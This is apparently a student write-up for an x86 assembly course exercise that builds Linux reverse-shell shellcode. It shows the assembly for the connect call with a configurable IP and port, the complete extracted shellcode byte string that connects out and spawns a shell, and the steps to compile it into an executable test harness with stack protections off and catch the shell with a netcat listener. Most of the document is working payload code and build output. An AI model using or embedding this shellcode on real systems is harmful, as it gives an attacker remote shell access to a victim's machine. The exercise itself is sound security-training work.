# Assignment #2: Reverse Shell
## Assignment
* Create a Shell_Reverse_TCP shellcode
  * Reverse connects to configured IP and Port
  * Execs shell on successful connection
* IP and Port should be easily configurable

## Strategy
The researching about sockets for the first assignment shows that for an outgoing connection we easily have to replace the bind, listen and accept part with a connect subcall.

## Solution
The code from assingment #1 is modified to represent the change from bind/listen/accept to connect:

```asm
	;SOCKETCALL (for SYS_CONNECT)
	xor eax,eax	
	mov al, 102	;syscall=102 for socketcall
	xor ebx,ebx
	mov bl, 3	;socket function=3 for SYS_CONNECT

	;SYS_CONNECT arguments (in reverse order for stack)
	;int connect(int sockfd, const struct sockaddr *addr, socklen_t addrlen);
	
	;Building sockaddr struct:
	push edx	;0 for from address (any)
	;##########CHANGEME##################################################CHANGEME###
	push dword 0xBA19A8C0	;192.168.25.186 for Destination in (REVERSE) Hex
	push word 0x5C11	;4444 for Destination Port in (REVERSE) Hex
	;##########CHANGEME##################################################ChANGEME###
	push word 0x02	;2 for AF_INET
	mov ecx,esp	;Pointer to sockaddr struct, comes on stack also

	;Main arguments for SYS_CONNECT (rev order)
	push 16		;16 for addrlen
	push ecx	;Pointer to sockaddr struct
	push esi	;sockfd
	mov ecx,esp	;Pointer to arguments
	int 0x80	;run syscall
```

Address and Port can easily be changed by putting them (in reverse Hexe encoding) in the marked positions.

The complete shellcode is available in the repository.

## Test
The testing procedure is alike the one from the frist assignment:
1. "Compiling" and linking the Assembler Shellcode
2. Extracting bytes with objdump (and checking for nullbytes)
3. Copy bytes into c-skeleton
4. Compiling the c programm
5. Setting up the netcat listener
6. Execute the c programm and spawn the reverse shell

```
sebi@slae:~/02_revshell$ nasm -f elf32 -o 02_revshell.o 02_revshell.asm 
sebi@slae:~/02_revshell$ ld -m elf_i386 -o 02_revshell 02_revshell.o
sebi@slae:~/02_revshell$ objdump -d 02_revshell | grep '[0-9a-f]:'|grep -v 'file'|cut -f2 -d:|cut -f1-8 -d' '|tr -s ' '|tr '\t' ' '|sed 's/ $//g'|sed 's/ /\\x/g'|paste -d '' -s |sed 's/^/"/'|sed 's/$/"/g'
"\x31\xc0\xb0\x66\x31\xdb\xb3\x01\x31\xd2\x52\x53\x6a\x02\x89\xe1\xcd\x80\x89\xc6\x31\xc0\xb0\x66\x31\xdb\xb3\x03\x52\x68\xc0\xa8\x19\xba\x66\x68\x11\x5c\x66\x6a\x02\x89\xe1\x6a\x10\x51\x56\x89\xe1\xcd\x80\x89\xf3\x31\xc9\xb1\x02\x31\xc0\xb0\x3f\xcd\x80\x49\x79\xf7\x31\xc0\xb0\x0b\x31\xc9\x31\xd2\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80"
sebi@slae:~/02_revshell$ cp ../01_bindshell/sctest.c ./
sebi@slae:~/02_revshell$ vim sctest.c 
sebi@slae:~/02_revshell$ gcc -fno-stack-protector -z execstack sctest.c -o shellcode
```

After setting up the listener we execute the programm:

![netcat proof](images/02_revshell/netcat.png)

It works as expected :)

All files can be found in the [repository](https://github.com/blauerbatzen/SLAE/tree/master/02_revshell).